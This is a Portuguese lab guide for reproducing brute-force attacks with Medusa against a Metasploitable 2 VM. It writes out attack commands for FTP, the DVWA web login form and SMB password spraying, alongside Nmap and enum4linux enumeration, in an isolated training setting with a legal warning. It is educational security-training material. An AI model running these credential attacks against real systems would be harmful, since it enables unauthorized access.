# Guia de Reprodução do Laboratório

Passo a passo completo para reproduzir o experimento **Simulação de Ataques de Força Bruta com Medusa** em ambiente controlado.

> ⚠️ **Aviso:** execute apenas em laboratório isolado (rede *host-only*, VMs próprias). Nunca ataque sistemas sem autorização explícita — a prática contra sistemas de terceiros é crime (art. 154-A do Código Penal, incluído pela Lei nº 14.155/2021).

---

## 1. Pré-requisitos

| Item | Versão sugerida | Finalidade |
|---|---|---|
| [Oracle VirtualBox](https://www.virtualbox.org/) | 7.x | Virtualização |
| [Kali Linux](https://www.kali.org/get-kali/) | Rolling 2025.x | Máquina atacante |
| [Metasploitable 2](https://docs.rapid7.com/metasploit/metasploitable-2/) | — | Máquina alvo |
| Medusa, Nmap, enum4linux, smbclient | pré-instalados no Kali | Ferramentas |

### Rede

1. No VirtualBox, crie (ou use) a rede **host-only** padrão (`vboxnet0`, `192.168.56.0/24`);
2. Configure **ambas as VMs** com adaptador em modo *Host-only*;
3. Confirme que não há adaptador NAT/Bridge ativo nas VMs durante os testes (isolamento total).

---

## 2. Etapa 1 — Preparação e verificação do ambiente

```bash
# Na VM alvo (Metasploitable 2) — login padrão: msfadmin / msfadmin
ip a
# anote o IP do alvo (ex.: 192.168.56.101 ou 192.168.56.102)

# Na VM atacante (Kali Linux)
ip a                                    # confirme o IP do atacante
ping -c 4 <IP_DO_ALVO>                  # valide a conectividade
```

> **Dica:** se o IP do alvo mudar após reinícios (DHCP da rede host-only), refaça a verificação e utilize sempre o endereço atual nos comandos seguintes.

---

## 3. Etapa 2 — Enumeração de serviços

### 3.1 Nmap (portas e versões)

```bash
nmap -sV -p 21,22,80,445,139 <IP_DO_ALVO>
```

Saída esperada (Metasploitable 2):

```
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
22/tcp   open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
80/tcp   open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
```

### 3.2 Verificação do DVWA

No navegador do Kali, acesse `http://<IP_DO_ALVO>/dvwa/` e faça um login de teste (ex.: `admin` / `123`). O DVWA está disponível no menu do Metasploitable ou em `http://<IP_DO_ALVO>/dvwa/login.php`.

---

## 4. Etapa 3 — Força bruta em FTP

```bash
# 4.1 Wordlists
echo -e 'user\nmsfadmin\nadmin\nroot' > users.txt
echo -e '123456\npassword\nqwerty\nmsfadmin' > pass.txt

# 4.2 Ataque (módulo FTP)
medusa -h <IP_DO_ALVO> -U users.txt -P pass.txt -M ftp -t 6

# 4.3 Validação do acesso
ftp <IP_DO_ALVO>
# usuário: msfadmin  |  senha: msfadmin
# Saída esperada: "230 login successful."
```

---

## 5. Etapa 4 — Força bruta no formulário web (DVWA)

### 5.1 Mapear o formulário

1. Abra `http://<IP_DO_ALVO>/dvwa/login.php` no Firefox;
2. Abra o **DevTools** (F12) → aba **Network**;
3. Submeta um login qualquer e inspecione a requisição **POST `login.php`**;
4. Anote:
   - **Campos:** `username`, `password`, `Login`;
   - **Mensagem de falha** no corpo da resposta: `Login failed`.

### 5.2 Executar o Medusa (módulo HTTP)

```bash
medusa -h <IP_DO_ALVO> -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```

| Parâmetro | Significado |
|---|---|
| `PAGE` | Caminho do formulário no servidor |
| `FORM` | Corpo da requisição POST com marcadores `^USER^`/`^PASS^` |
| `FAIL` | String na resposta que indica tentativa malsucedida |

### 5.3 Validar

Faça login manual no navegador com a credencial encontrada (`admin : password`) e confirme a mensagem *"You have logged in as 'admin'"*.

---

## 6. Etapa 5 — Enumeração e força bruta em SMB

```bash
# 6.1 Enumeração de usuários, grupos e NetBIOS
enum4linux -a <IP_DO_ALVO> > enum4_output.txt

# 6.2 Wordlists direcionadas (com os usuários enumerados)
echo -e 'user\nmsfadmin\nservice' > smb_users.txt
echo -e 'password\n123456\nWelcome123\nmsfadmin' > senhas_spray.txt

# 6.3 Ataque (módulo SMBNT)
medusa -h <IP_DO_ALVO> -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50

# 6.4 Validação — listagem de compartilhamentos
smbclient -L //<IP_DO_ALVO> -U msfadmin
```

> `-t 2` (conexões simultâneas por host) e `-T 50` (ritmo total) mantêm o ataque contido — o SMB é sensível a picos de conexão e pode travar o alvo.

---

## 7. Encerramento e boas práticas de documentação

- Salve as saídas de `nmap` e `enum4linux` para evidência (`> arquivo.txt`);
- Documente **cada comando executado**, o resultado observado e a interpretação;
- Capture telas nomeando-as pelo que demonstram (não por data/hora);
- Encerre as VMs ao terminar e **nunca** exponha o laboratório à Internet;
- Ao publicar o relatório, inclua sempre o aviso legal e as mitigaçãoes propostas.

## Solução de problemas comuns

| Problema | Causa provável | Correção |
|---|---|---|
| `ping` sem resposta | VMs em redes diferentes | Confira o modo do adaptador (host-only) em ambas |
| IP do alvo mudou | DHCP do host-only após restart | Reexecute `ip a` no alvo e atualize os comandos |
| Medusa não encontra credencial | Parâmetros `FORM`/`FAIL` errados | Reinspecione a requisição no DevTools |
| `enum4linux` vazio | SMB filtrado ou alvo errado | Confirme portas 139/445 com Nmap |
| DVWA inacessível | Serviço MySQL/Apache parado no alvo | `sudo service apache2 start && sudo service mysql start` (no alvo) |
